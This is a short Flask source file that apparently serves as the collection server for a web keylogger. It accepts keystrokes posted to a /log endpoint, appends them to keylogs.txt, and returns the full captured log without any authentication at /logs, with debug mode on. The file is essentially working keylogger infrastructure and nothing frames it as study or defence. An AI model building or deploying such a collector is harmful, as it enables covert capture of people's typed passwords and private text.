from flask import Flask, render_template, request
import os

app = Flask(__name__)
LOG_FILE = "keylogs.txt"


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/log", methods=["POST"])
def log_key():
    data = request.get_json()
    if data and "key" in data:
        with open(LOG_FILE, "a") as f:
            f.write(data["key"])
        return "Logged"
    return "Invalid data", 400


@app.route("/logs")
def get_logs():
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE, "r") as f:
            return f.read()
    return ""


if __name__ == "__main__":
    app.run(debug=True)
